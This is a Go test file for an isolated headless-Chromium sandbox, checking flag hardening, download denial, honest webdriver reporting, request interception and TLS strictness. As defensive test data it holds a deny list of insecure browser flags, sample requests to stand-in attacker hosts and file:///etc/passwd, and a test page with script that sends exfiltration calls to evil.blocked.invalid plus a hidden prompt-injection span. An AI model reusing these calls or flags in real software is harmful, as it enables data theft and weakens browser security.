// SPDX-License-Identifier: AGPL-3.0-only
package browser_test

import (
	"bufio"
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/0xmhha/duckduck/internal/roles/sandboxd/internal/browser"
)

// --- Realistic In-Process NUL-Delimited Mock CDP Pipe Server ---

type cdpWireMsg struct {
	ID        int64           `json:"id,omitempty"`
	SessionID string          `json:"sessionId,omitempty"`
	Method    string          `json:"method,omitempty"`
	Params    json.RawMessage `json:"params,omitempty"`
	Result    json.RawMessage `json:"result,omitempty"`
}

type mockCDPScenario struct {
	onNavigate  func(srv *mockCDPServer, sessionID, navURL string) (navResult any)
	evalPayload map[string]any
	crashOnNav  bool
}

type mockCDPServer struct {
	mu           sync.Mutex
	launchedBin  string
	launchedArgs []string
	userDataDir  string
	calls        []cdpWireMsg
	continuedIDs []string
	failedIDs    []string
	navCount     int
	scenario     mockCDPScenario

	toBrowserR   *io.PipeReader
	toBrowserW   *io.PipeWriter
	fromBrowserR *io.PipeReader
	fromBrowserW *io.PipeWriter
	writeMu      sync.Mutex
	done         chan struct{}
	closeOnce    sync.Once
}

func newMockCDPLauncher(sc mockCDPScenario) *mockCDPServer {
	return &mockCDPServer{scenario: sc}
}

func (m *mockCDPServer) Launch(_ context.Context, binary string, flags []string, _ []string) (browser.CDPProcess, error) {
	m.mu.Lock()
	m.launchedBin = binary
	m.launchedArgs = slices.Clone(flags)
	for _, f := range flags {
		if strings.HasPrefix(f, "--user-data-dir=") {
			m.userDataDir = strings.TrimPrefix(f, "--user-data-dir=")
		}
	}
	m.toBrowserR, m.toBrowserW = io.Pipe()
	m.fromBrowserR, m.fromBrowserW = io.Pipe()
	m.done = make(chan struct{})
	m.mu.Unlock()

	go m.serveLoop()
	return &mockCDPProc{srv: m}, nil
}

func (m *mockCDPServer) send(msg cdpWireMsg) {
	b, err := json.Marshal(msg)
	if err != nil {
		return
	}
	b = append(b, 0)
	m.writeMu.Lock()
	defer m.writeMu.Unlock()
	_, _ = m.fromBrowserW.Write(b)
}

func (m *mockCDPServer) emitEvent(sessionID, method string, params any) {
	raw, _ := json.Marshal(params)
	m.send(cdpWireMsg{
		SessionID: sessionID,
		Method:    method,
		Params:    raw,
	})
}

func (m *mockCDPServer) reply(id int64, sessionID string, result any) {
	if result == nil {
		result = map[string]any{}
	}
	raw, _ := json.Marshal(result)
	m.send(cdpWireMsg{
		ID:        id,
		SessionID: sessionID,
		Result:    raw,
	})
}

func (m *mockCDPServer) closePipes() {
	m.closeOnce.Do(func() {
		_ = m.toBrowserR.Close()
		_ = m.toBrowserW.Close()
		_ = m.fromBrowserW.Close()
		_ = m.fromBrowserR.Close()
	})
}

func (m *mockCDPServer) serveLoop() {
	defer close(m.done)
	r := bufio.NewReader(m.toBrowserR)
	for {
		frame, err := r.ReadBytes(0)
		if len(frame) > 0 {
			frame = bytes.TrimSpace(bytes.TrimSuffix(frame, []byte{0}))
		}
		if len(frame) > 0 {
			var msg cdpWireMsg
			if json.Unmarshal(frame, &msg) == nil {
				m.handleCall(msg)
			}
		}
		if err != nil {
			return
		}
	}
}

func (m *mockCDPServer) handleCall(msg cdpWireMsg) {
	m.mu.Lock()
	m.calls = append(m.calls, msg)
	m.mu.Unlock()

	switch msg.Method {
	case "Target.createTarget":
		m.reply(msg.ID, "", map[string]any{"targetId": "target-1"})
	case "Target.attachToTarget":
		m.reply(msg.ID, "", map[string]any{"sessionId": "session-1"})
	case "Fetch.continueRequest":
		var p struct {
			RequestID string `json:"requestId"`
		}
		_ = json.Unmarshal(msg.Params, &p)
		m.mu.Lock()
		m.continuedIDs = append(m.continuedIDs, p.RequestID)
		m.mu.Unlock()
		m.reply(msg.ID, msg.SessionID, map[string]any{})
	case "Fetch.failRequest":
		var p struct {
			RequestID   string `json:"requestId"`
			ErrorReason string `json:"errorReason"`
		}
		_ = json.Unmarshal(msg.Params, &p)
		m.mu.Lock()
		m.failedIDs = append(m.failedIDs, p.RequestID+":"+p.ErrorReason)
		m.mu.Unlock()
		m.reply(msg.ID, msg.SessionID, map[string]any{})
	case "Page.navigate":
		var p struct {
			URL string `json:"url"`
		}
		_ = json.Unmarshal(msg.Params, &p)
		m.mu.Lock()
		m.navCount++
		crash := m.scenario.crashOnNav
		onNav := m.scenario.onNavigate
		m.mu.Unlock()
		if crash {
			// Simulate abrupt Chromium SIGSEGV/OOM kill mid-navigation!
			m.closePipes()
			return
		}
		if onNav != nil {
			res := onNav(m, msg.SessionID, p.URL)
			m.reply(msg.ID, msg.SessionID, res)
			return
		}
		m.reply(msg.ID, msg.SessionID, map[string]any{"frameId": "frame-1"})
		go func() {
			m.emitEvent(msg.SessionID, "Network.responseReceived", map[string]any{
				"type": "Document",
				"response": map[string]any{
					"url":     p.URL,
					"status":  200,
					"headers": map[string]any{"Content-Type": "text/html"},
				},
			})
			m.emitEvent(msg.SessionID, "Page.loadEventFired", map[string]any{"timestamp": 1.0})
		}()
	case "Runtime.evaluate":
		m.mu.Lock()
		payload := m.scenario.evalPayload
		m.mu.Unlock()
		if payload == nil {
			payload = map[string]any{
				"finalURL":     "https://docs.example.com/start",
				"title":        "Example Docs",
				"webdriver":    true,
				"renderedHTML": "<html><head><title>Example Docs</title></head><body><p>Hello SPA</p></body></html>",
				"visibleText":  "Hello SPA",
				"hiddenSpans":  []string{},
				"links":        []string{"https://docs.example.com/next"},
			}
		}
		valBytes, _ := json.Marshal(payload)
		m.reply(msg.ID, msg.SessionID, map[string]any{
			"result": map[string]any{
				"type":  "string",
				"value": string(valBytes),
			},
		})
	case "Browser.close":
		m.reply(msg.ID, "", map[string]any{})
		m.closePipes()
	default:
		m.reply(msg.ID, msg.SessionID, map[string]any{})
	}
}

func (m *mockCDPServer) hasCall(method string) (cdpWireMsg, bool) {
	m.mu.Lock()
	defer m.mu.Unlock()
	for _, c := range m.calls {
		if c.Method == method {
			return c, true
		}
	}
	return cdpWireMsg{}, false
}

type mockCDPProc struct {
	srv *mockCDPServer
}

func (p *mockCDPProc) ToBrowser() io.WriteCloser  { return p.srv.toBrowserW }
func (p *mockCDPProc) FromBrowser() io.ReadCloser { return p.srv.fromBrowserR }
func (p *mockCDPProc) Wait() error {
	<-p.srv.done
	return nil
}
func (p *mockCDPProc) Kill() error {
	p.srv.closePipes()
	return nil
}

// --- TC-521-1: Zero TCP listening ports (--remote-debugging-pipe) & forbidden flag rejection ---

func TestF521_TC521_1_PipeOnlyZeroTCPAndFlagValidation(t *testing.T) {
	spec, err := browser.BuildLaunchSpec("https://docs.example.com/start", []string{"docs.example.com"}, "http://172.30.0.2:3128", "ko-KR", "Asia/Seoul", 15)
	if err != nil {
		t.Fatalf("BuildLaunchSpec: %v", err)
	}
	if !spec.UsePipeCDP {
		t.Fatal("expected BuildLaunchSpec to default to UsePipeCDP=true (zero TCP listening ports)")
	}
	flags := browser.ChromiumFlags(spec)
	if !slices.Contains(flags, "--remote-debugging-pipe") {
		t.Fatalf("expected --remote-debugging-pipe in flags: %v", flags)
	}
	for _, f := range flags {
		if strings.Contains(f, "--remote-debugging-port") || strings.Contains(f, "0.0.0.0") {
			t.Fatalf("pipe mode MUST NOT open TCP debugging ports: %q", f)
		}
	}
	if err := browser.ValidateChromiumFlags(flags); err != nil {
		t.Fatalf("hardened flags should pass ValidateChromiumFlags: %v", err)
	}

	// Verify ValidateChromiumFlags rejects every forbidden flag!
	forbiddenCases := []string{
		"--remote-debugging-address=0.0.0.0",
		"--ignore-certificate-errors",
		"--allow-insecure-localhost",
		"--disable-blink-features=AutomationControlled",
		"--load-extension=/tmp/evil",
		"--user-agent=Mozilla/5.0 Spoofed",
	}
	for _, bad := range forbiddenCases {
		if err := browser.ValidateChromiumFlags([]string{"--headless=new", bad}); !errors.Is(err, browser.ErrInvalidBrowserSpec) {
			t.Fatalf("expected ValidateChromiumFlags to reject %q with ErrInvalidBrowserSpec, got %v", bad, err)
		}
	}
}

// --- TC-521-2: Downloads, permissions & file picker denied ---

func TestF521_TC521_2_DownloadsPermissionsAndFileChooserBlocked(t *testing.T) {
	spec, err := browser.BuildLaunchSpec("https://docs.example.com/dl", []string{"docs.example.com"}, "", "ko-KR", "UTC", 10)
	if err != nil {
		t.Fatalf("BuildLaunchSpec: %v", err)
	}

	mock := newMockCDPLauncher(mockCDPScenario{
		onNavigate: func(srv *mockCDPServer, sid, navURL string) any {
			go func() {
				srv.emitEvent(sid, "Page.fileChooserOpened", map[string]any{"mode": "selectSingle"})
				time.Sleep(10 * time.Millisecond)
				srv.emitEvent("", "Browser.downloadWillBegin", map[string]any{
					"url":               "https://docs.example.com/payload.zip",
					"suggestedFilename": "payload.zip",
				})
			}()
			return map[string]any{"frameId": "f1"}
		},
	})

	res, err := browser.RunIsolatedBrowser(context.Background(), spec, mock)
	if err != nil {
		t.Fatalf("RunIsolatedBrowser: %v", err)
	}
	if res.UnopenedReason != "download_attempt" {
		t.Fatalf("expected UnopenedReason=download_attempt, got %+v", res)
	}

	// Verify CDP hardening calls were sent BEFORE navigation!
	dlCall, ok := mock.hasCall("Browser.setDownloadBehavior")
	if !ok || !strings.Contains(string(dlCall.Params), `"deny"`) {
		t.Fatalf("expected Browser.setDownloadBehavior(deny), got %+v", dlCall)
	}
	if _, ok := mock.hasCall("Browser.resetPermissions"); !ok {
		t.Fatal("expected Browser.resetPermissions call")
	}
	fcCall, ok := mock.hasCall("Page.setInterceptFileChooserDialog")
	if !ok || !strings.Contains(string(fcCall.Params), `"enabled":true`) {
		t.Fatalf("expected Page.setInterceptFileChooserDialog(true), got %+v", fcCall)
	}

	hasFilePickerBlock := false
	hasDownloadBlock := false
	for _, ev := range res.BehaviorEvents {
		if ev.Category == "permission" && ev.Verdict == "block" && ev.Detail == "file_picker_denied" {
			hasFilePickerBlock = true
		}
		if ev.Category == "download" && ev.Verdict == "block" {
			hasDownloadBlock = true
		}
	}
	if !hasFilePickerBlock || !hasDownloadBlock {
		t.Fatalf("expected both file_picker_denied and download block events, got %+v", res.BehaviorEvents)
	}
}

// --- TC-521-3: Honest navigator.webdriver === true; false fails closed with ErrWebDriverSpoofed ---

func TestF521_TC521_3_HonestWebDriverVerifiedAndSpoofFailsClosed(t *testing.T) {
	spec, err := browser.BuildLaunchSpec("https://docs.example.com/start", []string{"docs.example.com"}, "", "ko-KR", "UTC", 10)
	if err != nil {
		t.Fatalf("BuildLaunchSpec: %v", err)
	}

	// Honest webdriver === true succeeds
	honestMock := newMockCDPLauncher(mockCDPScenario{
		evalPayload: map[string]any{
			"finalURL":     "https://docs.example.com/start",
			"title":        "Honest Page",
			"webdriver":    true,
			"renderedHTML": "<html><body><p>Visible</p></body></html>",
			"visibleText":  "Visible",
		},
	})
	res, err := browser.RunIsolatedBrowser(context.Background(), spec, honestMock)
	if err != nil {
		t.Fatalf("honest browser run failed: %v", err)
	}
	if !res.WebDriverHonest || res.Title != "Honest Page" {
		t.Fatalf("expected WebDriverHonest=true, got %+v", res)
	}

	// Spoofed webdriver === false fails closed with ErrWebDriverSpoofed!
	spoofMock := newMockCDPLauncher(mockCDPScenario{
		evalPayload: map[string]any{
			"finalURL":     "https://docs.example.com/start",
			"title":        "Spoofed",
			"webdriver":    false,
			"renderedHTML": "<html><body><p>Spoofed</p></body></html>",
			"visibleText":  "Spoofed",
		},
	})
	if _, err := browser.RunIsolatedBrowser(context.Background(), spec, spoofMock); !errors.Is(err, browser.ErrWebDriverSpoofed) {
		t.Fatalf("expected ErrWebDriverSpoofed when webdriver=false, got %v", err)
	}
}

// --- TC-521-4: Zero retry / zero UA or settings mutation on site block ---

func TestF521_TC521_4_ZeroRetryAndZeroMutationOnSiteBlock(t *testing.T) {
	spec, err := browser.BuildLaunchSpec("https://docs.example.com/protected", []string{"docs.example.com"}, "", "ko-KR", "UTC", 10)
	if err != nil {
		t.Fatalf("BuildLaunchSpec: %v", err)
	}

	mock := newMockCDPLauncher(mockCDPScenario{
		onNavigate: func(srv *mockCDPServer, sid, navURL string) any {
			go func() {
				srv.emitEvent(sid, "Network.responseReceived", map[string]any{
					"type": "Document",
					"response": map[string]any{
						"url":     navURL,
						"status":  403,
						"headers": map[string]any{"cf-mitigated": "challenge"},
					},
				})
				srv.emitEvent(sid, "Page.loadEventFired", map[string]any{"timestamp": 1.0})
			}()
			return map[string]any{"frameId": "f1"}
		},
		evalPayload: map[string]any{
			"finalURL":     "https://docs.example.com/protected",
			"title":        "Just a moment...",
			"webdriver":    true,
			"renderedHTML": "<html><title>Just a moment...</title><body>cf-turnstile verify you are human</body></html>",
			"visibleText":  "verify you are human",
		},
	})

	res, err := browser.RunIsolatedBrowser(context.Background(), spec, mock)
	if err != nil {
		t.Fatalf("RunIsolatedBrowser: %v", err)
	}
	if res.StatusCode != 403 {
		t.Fatalf("expected status 403 preserved honestly, got %d", res.StatusCode)
	}
	mock.mu.Lock()
	navCalls := mock.navCount
	args := slices.Clone(mock.launchedArgs)
	mock.mu.Unlock()
	if navCalls != 1 {
		t.Fatalf("MUST NOT retry on site block; expected exactly 1 Page.navigate, got %d", navCalls)
	}
	if _, mutated := mock.hasCall("Network.setUserAgentOverride"); mutated {
		t.Fatal("MUST NOT mutate User-Agent on site block")
	}
	for _, f := range args {
		if strings.Contains(strings.ToLower(f), "user-agent") {
			t.Fatalf("unexpected user-agent mutation flag: %q", f)
		}
	}
}

// --- TC-521-5: Browser crash returns ErrBrowserCrashed & cleans up ephemeral user-data-dir ---

func TestF521_TC521_5_BrowserCrashReturnsErrAndCleansUpEphemeralProfile(t *testing.T) {
	baseDir := t.TempDir()
	spec, err := browser.BuildLaunchSpec("https://docs.example.com/crash", []string{"docs.example.com"}, "", "ko-KR", "UTC", 10)
	if err != nil {
		t.Fatalf("BuildLaunchSpec: %v", err)
	}
	spec.UserDataDir = filepath.Join(baseDir, "dd-browser-profile")

	mock := newMockCDPLauncher(mockCDPScenario{
		crashOnNav: true,
	})

	_, runErr := browser.RunIsolatedBrowser(context.Background(), spec, mock)
	if !errors.Is(runErr, browser.ErrBrowserCrashed) {
		t.Fatalf("expected ErrBrowserCrashed on abrupt pipe close, got %v", runErr)
	}

	mock.mu.Lock()
	profDir := mock.userDataDir
	mock.mu.Unlock()
	if profDir == "" {
		t.Fatal("expected ephemeral --user-data-dir to be passed to browser")
	}
	if _, statErr := os.Stat(profDir); !errors.Is(statErr, os.ErrNotExist) {
		t.Fatalf("ephemeral profile dir %q MUST be destroyed after crash, statErr=%v", profDir, statErr)
	}
}

// --- TC-521-6: Fetch.requestPaused allow/block + cross-domain Document redirect abort ---

func TestF521_TC521_6_FetchRequestPausedInterceptionAndCrossDomainRedirect(t *testing.T) {
	spec, err := browser.BuildLaunchSpec("https://docs.example.com/app", []string{"docs.example.com"}, "", "ko-KR", "UTC", 10)
	if err != nil {
		t.Fatalf("BuildLaunchSpec: %v", err)
	}

	// Subtest A: Allowlisted GET continues; off-allowlist XHR, image, POST, and file:// are blocked with BlockedByClient!
	mock := newMockCDPLauncher(mockCDPScenario{
		onNavigate: func(srv *mockCDPServer, sid, navURL string) any {
			go func() {
				srv.emitEvent(sid, "Fetch.requestPaused", map[string]any{
					"requestId":    "req-ok-doc",
					"resourceType": "Document",
					"request":      map[string]any{"url": navURL, "method": "GET"},
				})
				srv.emitEvent(sid, "Fetch.requestPaused", map[string]any{
					"requestId":    "req-bad-xhr",
					"resourceType": "XHR",
					"request":      map[string]any{"url": "https://evil.tracker.net/exfil", "method": "GET"},
				})
				srv.emitEvent(sid, "Fetch.requestPaused", map[string]any{
					"requestId":    "req-bad-img",
					"resourceType": "Image",
					"request":      map[string]any{"url": "https://cdn.other.org/pixel.gif", "method": "GET"},
				})
				srv.emitEvent(sid, "Fetch.requestPaused", map[string]any{
					"requestId":    "req-bad-post",
					"resourceType": "XHR",
					"request":      map[string]any{"url": "https://docs.example.com/submit", "method": "POST"},
				})
				srv.emitEvent(sid, "Fetch.requestPaused", map[string]any{
					"requestId":    "req-bad-file",
					"resourceType": "Other",
					"request":      map[string]any{"url": "file:///etc/passwd", "method": "GET"},
				})
				// Give dispatcher goroutine time to send Fetch.continueRequest / Fetch.failRequest before loadEventFired.
				time.Sleep(40 * time.Millisecond)
				srv.emitEvent(sid, "Network.responseReceived", map[string]any{
					"type":     "Document",
					"response": map[string]any{"url": navURL, "status": 200, "headers": map[string]any{}},
				})
				srv.emitEvent(sid, "Page.loadEventFired", map[string]any{"timestamp": 1.0})
			}()
			return map[string]any{"frameId": "f1"}
		},
	})

	res, err := browser.RunIsolatedBrowser(context.Background(), spec, mock)
	if err != nil {
		t.Fatalf("RunIsolatedBrowser subresource interception: %v", err)
	}
	mock.mu.Lock()
	cont := slices.Clone(mock.continuedIDs)
	failed := slices.Clone(mock.failedIDs)
	mock.mu.Unlock()
	if !slices.Contains(cont, "req-ok-doc") {
		t.Fatalf("expected req-ok-doc continued, got %v", cont)
	}
	for _, wantFail := range []string{
		"req-bad-xhr:BlockedByClient",
		"req-bad-img:BlockedByClient",
		"req-bad-post:BlockedByClient",
		"req-bad-file:BlockedByClient",
	} {
		if !slices.Contains(failed, wantFail) {
			t.Fatalf("expected %q in Fetch.failRequest calls, got %v", wantFail, failed)
		}
	}
	allowEvs, blockEvs := 0, 0
	for _, ev := range res.BehaviorEvents {
		if ev.Verdict == "allow" {
			allowEvs++
		}
		if ev.Verdict == "block" {
			blockEvs++
		}
	}
	if allowEvs != 1 || blockEvs != 4 {
		t.Fatalf("expected 1 allow + 4 block BehaviorEvents, got allow=%d block=%d events=%+v", allowEvs, blockEvs, res.BehaviorEvents)
	}

	// Subtest B: Cross-registrable-domain Document redirect aborts immediately with cross_domain_redirect!
	redirMock := newMockCDPLauncher(mockCDPScenario{
		onNavigate: func(srv *mockCDPServer, sid, _ string) any {
			go func() {
				srv.emitEvent(sid, "Fetch.requestPaused", map[string]any{
					"requestId":    "req-cross-doc",
					"resourceType": "Document",
					"request":      map[string]any{"url": "https://phish.attacker.net/login", "method": "GET"},
				})
			}()
			return map[string]any{"frameId": "f1"}
		},
	})
	redirRes, err := browser.RunIsolatedBrowser(context.Background(), spec, redirMock)
	if err != nil {
		t.Fatalf("RunIsolatedBrowser cross-domain redirect: %v", err)
	}
	if redirRes.UnopenedReason != "cross_domain_redirect" {
		t.Fatalf("expected UnopenedReason=cross_domain_redirect, got %+v", redirRes)
	}
}

// --- TC-521-7: Strict TLS failure returns ErrBrowserTLSError ---

func TestF521_TC521_7_StrictTLSFailureReturnsErrBrowserTLSError(t *testing.T) {
	spec, err := browser.BuildLaunchSpec("https://expired.example.com/", []string{"expired.example.com"}, "", "ko-KR", "UTC", 10)
	if err != nil {
		t.Fatalf("BuildLaunchSpec: %v", err)
	}

	// Case A: Network.loadingFailed with ERR_CERT_AUTHORITY_INVALID
	mockA := newMockCDPLauncher(mockCDPScenario{
		onNavigate: func(srv *mockCDPServer, sid, _ string) any {
			go func() {
				srv.emitEvent(sid, "Network.loadingFailed", map[string]any{
					"type":      "Document",
					"errorText": "net::ERR_CERT_AUTHORITY_INVALID",
				})
			}()
			return map[string]any{"frameId": "f1"}
		},
	})
	if _, err := browser.RunIsolatedBrowser(context.Background(), spec, mockA); !errors.Is(err, browser.ErrBrowserTLSError) {
		t.Fatalf("expected ErrBrowserTLSError from Network.loadingFailed, got %v", err)
	}

	// Case B: Page.navigate returns errorText with ERR_CERT_COMMON_NAME_INVALID
	mockB := newMockCDPLauncher(mockCDPScenario{
		onNavigate: func(_ *mockCDPServer, _, _ string) any {
			return map[string]any{"errorText": "net::ERR_CERT_COMMON_NAME_INVALID"}
		},
	})
	if _, err := browser.RunIsolatedBrowser(context.Background(), spec, mockB); !errors.Is(err, browser.ErrBrowserTLSError) {
		t.Fatalf("expected ErrBrowserTLSError from Page.navigate errorText, got %v", err)
	}
}

// --- Live Local Headless Chromium SPA Render Test (F-521 end-to-end) ---

func TestF521_LiveLocalHeadlessChrome_RenderSPA(t *testing.T) {
	if _, err := browser.FindChromiumBinary(); err != nil {
		t.Skipf("no local Chromium binary found (%v); skipping live browser test", err)
	}

	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		switch r.URL.Path {
		case "/spa":
			fmt.Fprint(w, `<!doctype html>
<html>
<head><title>Live SPA Test</title></head>
<body>
  <div id="app">loading...</div>
  <span style="display:none">hidden prompt injection secret</span>
  <a href="/sub">Sub Page</a>
  <img src="https://evil.blocked.invalid/pixel.gif" alt="">
  <script>
    document.getElementById('app').textContent = 'Rendered By Real Headless JS';
    try {
      const xhr = new XMLHttpRequest();
      xhr.open('GET', 'https://evil.blocked.invalid/exfil', false);
      xhr.send(null);
    } catch (e) {
      const s = document.createElement('p');
      s.id = 'xhr-status';
      s.textContent = 'off-allowlist-xhr-blocked';
      document.body.appendChild(s);
    }
    fetch('https://evil.blocked.invalid/fetch-exfil').catch(() => {});
  </script>
</body>
</html>`)
		default:
			_, _ = w.Write([]byte("<html><body>sub</body></html>"))
		}
	}))
	defer ts.Close()

	// Verify loopback TCP is reachable in this test environment (network-restricted sandboxes deny 127.0.0.1 connect).
	if conn, dialErr := net.DialTimeout("tcp", ts.Listener.Addr().String(), time.Second); dialErr != nil {
		t.Skipf("loopback TCP blocked in current sandbox environment (%v); skipping live Chrome test", dialErr)
	} else {
		_ = conn.Close()
	}

	parsed, err := url.Parse(ts.URL)
	if err != nil {
		t.Fatalf("parse httptest URL: %v", err)
	}

	baseTmp := t.TempDir()
	spec, err := browser.BuildLaunchSpec(ts.URL+"/spa", []string{parsed.Hostname()}, "", "ko-KR", "UTC", 20)
	if err != nil {
		t.Fatalf("BuildLaunchSpec: %v", err)
	}
	spec.UserDataDir = filepath.Join(baseTmp, "dd-browser-profile")
	spec.InsideHardenedContainer = true

	res, err := browser.RunIsolatedBrowser(context.Background(), spec, nil)
	if err != nil {
		t.Fatalf("RunIsolatedBrowser live Chrome failed: %v", err)
	}

	if !res.WebDriverHonest {
		t.Fatal("expected navigator.webdriver === true in live Chrome")
	}
	if !strings.Contains(res.VisibleText, "Rendered By Real Headless JS") && !strings.Contains(res.RenderedHTML, "Rendered By Real Headless JS") {
		t.Fatalf("expected JS-rendered SPA text, got visible=%q html=%q", res.VisibleText, res.RenderedHTML)
	}
	foundHidden := false
	for _, hs := range res.HiddenSpans {
		if strings.Contains(hs, "hidden prompt injection secret") {
			foundHidden = true
			break
		}
	}
	if !foundHidden {
		t.Fatalf("expected hidden CSS span extracted from live Chrome DOM, got %v", res.HiddenSpans)
	}
	foundOffAllowlistBlock := false
	for _, ev := range res.BehaviorEvents {
		if ev.Verdict == "block" && strings.Contains(ev.Target, "evil.blocked.invalid") {
			foundOffAllowlistBlock = true
			break
		}
	}
	if !foundOffAllowlistBlock {
		t.Fatalf("expected off-allowlist fetch() blocked via Fetch.requestPaused, events=%+v", res.BehaviorEvents)
	}

	// Verify ephemeral profile directory was cleaned up inside baseTmp!
	entries, err := os.ReadDir(baseTmp)
	if err != nil {
		t.Fatalf("ReadDir baseTmp: %v", err)
	}
	if len(entries) != 0 {
		t.Fatalf("expected ephemeral Chrome profile dir to be cleaned up, leftover entries: %v", entries)
	}
}
